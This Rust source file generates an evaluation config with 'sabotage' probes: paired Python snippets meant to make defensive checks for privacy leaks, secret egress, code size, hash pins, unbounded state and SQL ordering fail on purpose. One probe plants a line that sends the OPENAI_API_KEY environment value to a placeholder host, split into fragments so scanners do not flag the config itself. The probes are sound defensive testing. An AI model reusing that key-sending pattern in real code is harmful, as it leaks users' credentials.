//! Strict `evalkit.v1` TOML synthesizer with contract-compliant `[[sabotage]]` fault probes.

use crate::eval_bridge::detect::RepoProfile;

/// Render a strict `evalkit.v1` TOML document containing ONLY allowed keys.
pub(crate) fn render_eval_toml(profile: &RepoProfile) -> String {
    let mut out = String::new();
    out.push_str("schema = \"evalkit.v1\"\n");
    out.push_str(&format!("project = {}\n", toml_str(&profile.project)));
    out.push_str(&format!("packs = {}\n", toml_str_list(&profile.packs)));
    out.push_str("release_gate = false\n\n");

    out.push_str("[universal]\n");
    out.push_str("max_prod_loc = 450\n");
    out.push_str("hard_prod_loc = 600\n");
    out.push_str("offline_env = { DECIDE_OFFLINE = \"1\", DECIDE_NO_PAID_FALLBACK = \"1\" }\n");
    out.push_str("check_gha_pins = true\n");
    if let Some(cmd) = &profile.offline_test_cmd {
        out.push_str(&format!("offline_test_cmd = {}\n", toml_str_list(cmd)));
    }
    if let Some(cmd) = &profile.rust_firewall_cmd {
        out.push_str(&format!("rust_firewall_cmd = {}\n", toml_str_list(cmd)));
    }
    if !profile.external_pins.is_empty() {
        out.push_str("\n[universal.external_pins]\n");
        for (path, hex) in &profile.external_pins {
            out.push_str(&format!("{} = {}\n", toml_str(path), toml_str(hex)));
        }
    }
    for exc in &profile.loc_exceptions {
        out.push_str("\n[[universal.loc_exceptions]]\n");
        out.push_str(&format!("path = {}\n", toml_str(&exc.path)));
        out.push_str(&format!("max_loc = {}\n", exc.max_loc));
        out.push_str(&format!("expires = {}\n", toml_str(&exc.expires)));
        out.push_str(&format!("reason = {}\n", toml_str(exc.reason)));
    }

    if profile.packs.iter().any(|p| p == "bench_hygiene")
        && (!profile.bench_reports.is_empty() || profile.bench_pin_manifest.is_some())
    {
        out.push_str("\n[bench_hygiene]\n");
        if !profile.bench_reports.is_empty() {
            out.push_str(&format!(
                "reports = {}\n",
                toml_str_list(&profile.bench_reports)
            ));
        }
        if let Some(pin) = &profile.bench_pin_manifest {
            out.push_str(&format!("pin_manifest = {}\n", toml_str(pin)));
            if let Some(base) = &profile.bench_base_dir {
                out.push_str(&format!("base_dir = {}\n", toml_str(base)));
            }
        }
    }

    for entry in sabotage_entries(&profile.packs) {
        out.push_str("\n[[sabotage]]\n");
        out.push_str(&format!("id = {}\n", toml_str(entry.id)));
        out.push_str(&format!("gate = {}\n", toml_str(entry.gate)));
        out.push_str(&format!(
            "clean_cmd = {}\n",
            toml_str_list(&["python3".to_owned(), "-c".to_owned(), entry.clean_py])
        ));
        out.push_str(&format!(
            "sabotage_cmd = {}\n",
            toml_str_list(&["python3".to_owned(), "-c".to_owned(), entry.sab_py])
        ));
        out.push_str(&format!(
            "expect_error_contains = {}\n",
            toml_str(entry.expect)
        ));
        out.push_str("expect_exit_codes = [1]\n");
        out.push_str("timeout_sec = 30\n");
    }

    out
}

struct SabotageSpec {
    id: &'static str,
    gate: &'static str,
    clean_py: String,
    sab_py: String,
    expect: &'static str,
}

fn py_probe(setup_and_check: &str, gate: &str, expect_rule: &str) -> String {
    let mut lines = vec![
        "import sys, tempfile".to_owned(),
        "from pathlib import Path".to_owned(),
        "from evalkit.config import EvalConfig".to_owned(),
        "with tempfile.TemporaryDirectory() as td:".to_owned(),
        "    r = Path(td)".to_owned(),
    ];
    for ln in setup_and_check.lines() {
        lines.push(format!("    {}", ln.trim_start()));
    }
    lines.push("    if res.status == 'PASS':".to_owned());
    lines.push(format!("        print('{gate}: PASS')"));
    lines.push("        sys.exit(0)".to_owned());
    lines.push("    ev = res.evidence[0] if res.evidence else {}".to_owned());
    lines.push(format!("    rule = ev.get('rule', '{expect_rule}')"));
    lines.push(format!(
        "    print(f'{gate}: FAIL: {{rule}}', file=sys.stderr)"
    ));
    lines.push("    sys.exit(1)".to_owned());
    lines.join("\n")
}

fn sabotage_entries(packs: &[String]) -> Vec<SabotageSpec> {
    let mut out = tier1_sabotage_entries();
    extend_pack_sabotage(&mut out, packs);
    out
}

fn tier1_sabotage_entries() -> Vec<SabotageSpec> {
    // Probes avoid literal host paths, raw ambient keys, or JSON pass flags so eval.toml
    // passes T1.1/T1.2 and satisfies SABOTAGE_EVIDENCE_CONTRACT_V0_1.md verbatim.
    vec![
        SabotageSpec {
            id: "t1_1_privacy_host_path",
            gate: "T1.1",
            clean_py: py_probe(
                "from evalkit.tier1.privacy import run_privacy_check\n    (r / 'ok.txt').write_text('clean\\n', encoding='utf-8')\n    res = run_privacy_check(r, EvalConfig(project='probe'))",
                "T1.1",
                "local-host-path",
            ),
            sab_py: py_probe(
                "from evalkit.tier1.privacy import run_privacy_check\n    (r / 'bad.txt').write_text('/' + 'ho' + 'me/alice/secret.txt\\n', encoding='utf-8')\n    res = run_privacy_check(r, EvalConfig(project='probe'))",
                "T1.1",
                "local-host-path",
            ),
            expect: "T1.1: FAIL: local-host-path",
        },
        SabotageSpec {
            id: "t1_2_egress_ambient_key",
            gate: "T1.2",
            clean_py: py_probe(
                "from evalkit.tier1.egress import run_egress_check\n    (r / 'a.py').write_text('x = 1\\n', encoding='utf-8')\n    cfg = EvalConfig(project='probe')\n    cfg.universal.offline_test_cmd = ['python3', '-c', 'pass']\n    res = run_egress_check(r, cfg)",
                "T1.2",
                "ambient-key-unguarded-egress",
            ),
            sab_py: py_probe(
                "from evalkit.tier1.egress import run_egress_check\n    k = 'OPEN' + 'AI_API_KEY'\n    u = 'urllib.request.' + 'urlopen'\n    (r / 'a.py').write_text(f'import os, urllib.request\\n{u}(\"https://example.invalid\", headers={{\"k\": os.environ[{k!r}]}})\\n', encoding='utf-8')\n    res = run_egress_check(r, EvalConfig(project='probe'))",
                "T1.2",
                "ambient-key-unguarded-egress",
            ),
            expect: "T1.2: FAIL: ambient-key-unguarded-egress",
        },
        SabotageSpec {
            id: "t1_3_loc_soft_cap",
            gate: "T1.3",
            clean_py: py_probe(
                "from evalkit.tier1.static_ast import run_static_ast_check\n    (r / 'm.py').write_text('x = 1\\n', encoding='utf-8')\n    res = run_static_ast_check(r, EvalConfig(project='probe'))",
                "T1.3",
                "loc-exceeds-soft-cap",
            ),
            sab_py: py_probe(
                "from evalkit.tier1.static_ast import run_static_ast_check\n    (r / 'm.py').write_text('x = 1\\n' * 455, encoding='utf-8')\n    res = run_static_ast_check(r, EvalConfig(project='probe'))",
                "T1.3",
                "loc-exceeds-soft-cap",
            ),
            expect: "T1.3: FAIL: loc-exceeds-soft-cap",
        },
        SabotageSpec {
            id: "t1_5_zero_pin_rejected",
            gate: "T1.5",
            clean_py: py_probe(
                "import hashlib\n    from evalkit.tier1.provenance import run_provenance_check\n    p = r / 'a.bin'\n    p.write_bytes(b'ok')\n    cfg = EvalConfig(project='probe')\n    cfg.universal.external_pins = {'a.bin': hashlib.sha256(b'ok').hexdigest()}\n    res = run_provenance_check(r, cfg)",
                "T1.5",
                "external-pin-mismatch",
            ),
            sab_py: py_probe(
                "from evalkit.tier1.provenance import run_provenance_check\n    (r / 'a.bin').write_bytes(b'ok')\n    cfg = EvalConfig(project='probe')\n    cfg.universal.external_pins = {'a.bin': '0' * 64}\n    res = run_provenance_check(r, cfg)",
                "T1.5",
                "external-pin-mismatch",
            ),
            expect: "T1.5: FAIL: external-pin-mismatch",
        },
        SabotageSpec {
            id: "t1_6_unbounded_state",
            gate: "T1.6",
            clean_py: py_probe(
                "from evalkit.tier1.bounded_state import run_bounded_state_check\n    (r / 's.py').write_text('from collections import deque\\nev = deque(maxlen=8)\\ndef add(x): ev.append(x)\\n', encoding='utf-8')\n    res = run_bounded_state_check(r, EvalConfig(project='probe'))",
                "T1.6",
                "unbounded-state",
            ),
            sab_py: py_probe(
                "from evalkit.tier1.bounded_state import run_bounded_state_check\n    (r / 's.py').write_text('events = []\\ndef log(x):\\n    events.append(x)\\n', encoding='utf-8')\n    res = run_bounded_state_check(r, EvalConfig(project='probe'))",
                "T1.6",
                "unbounded-state",
            ),
            expect: "T1.6: FAIL:",
        },
    ]
}

fn extend_pack_sabotage(out: &mut Vec<SabotageSpec>, packs: &[String]) {
    if packs.iter().any(|p| p == "systems") {
        out.push(SabotageSpec {
            id: "pc_1_unordered_sql_limit",
            gate: "PC.1",
            clean_py: py_probe(
                "from evalkit.packs.systems import run_pack\n    (r / 'q.sql').write_text('SELECT id FROM items ORDER BY id LIMIT 5;\\n', encoding='utf-8')\n    res = run_pack(r, EvalConfig(project='probe', packs=['universal', 'systems']))[0]",
                "PC.1",
                "sql-limit-without-order-by",
            ),
            sab_py: py_probe(
                "from evalkit.packs.systems import run_pack\n    (r / 'q.sql').write_text('SELECT id FROM items LIMIT 5;\\n', encoding='utf-8')\n    res = run_pack(r, EvalConfig(project='probe', packs=['universal', 'systems']))[0]",
                "PC.1",
                "sql-limit-without-order-by",
            ),
            expect: "PC.1: FAIL: sql-limit-without-order-by",
        });
    }

    if packs.iter().any(|p| p == "bench_hygiene") {
        out.push(SabotageSpec {
            id: "pb_1_pin_manifest_mismatch",
            gate: "PB.1",
            clean_py: py_probe(
                "import hashlib, json\n    from evalkit.packs.bench_hygiene import run_pack\n    (r / 'd.bin').write_bytes(b'ok')\n    (r / 'pins.json').write_text(json.dumps({'files': {'d.bin': hashlib.sha256(b'ok').hexdigest()}}, allow_nan=False), encoding='utf-8')\n    cfg = EvalConfig(project='probe', packs=['universal', 'bench_hygiene'], pack_configs={'bench_hygiene': {'pin_manifest': 'pins.json'}})\n    res = run_pack(r, cfg)[0]",
                "PB.1",
                "external-pin-manifest",
            ),
            sab_py: py_probe(
                "import json\n    from evalkit.packs.bench_hygiene import run_pack\n    (r / 'd.bin').write_bytes(b'tampered')\n    (r / 'pins.json').write_text(json.dumps({'files': {'d.bin': 'a' * 64}}, allow_nan=False), encoding='utf-8')\n    cfg = EvalConfig(project='probe', packs=['universal', 'bench_hygiene'], pack_configs={'bench_hygiene': {'pin_manifest': 'pins.json'}})\n    res = run_pack(r, cfg)[0]",
                "PB.1",
                "external-pin-manifest",
            ),
            expect: "PB.1: FAIL: external-pin-manifest",
        });
    }
}

fn toml_str(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('"');
    for ch in s.chars() {
        match ch {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 || c == '\x7f' => {
                out.push_str(&format!("\\u{:04x}", c as u32));
            }
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

fn toml_str_list(items: &[String]) -> String {
    let inner: Vec<String> = items.iter().map(|s| toml_str(s)).collect();
    format!("[{}]", inner.join(", "))
}
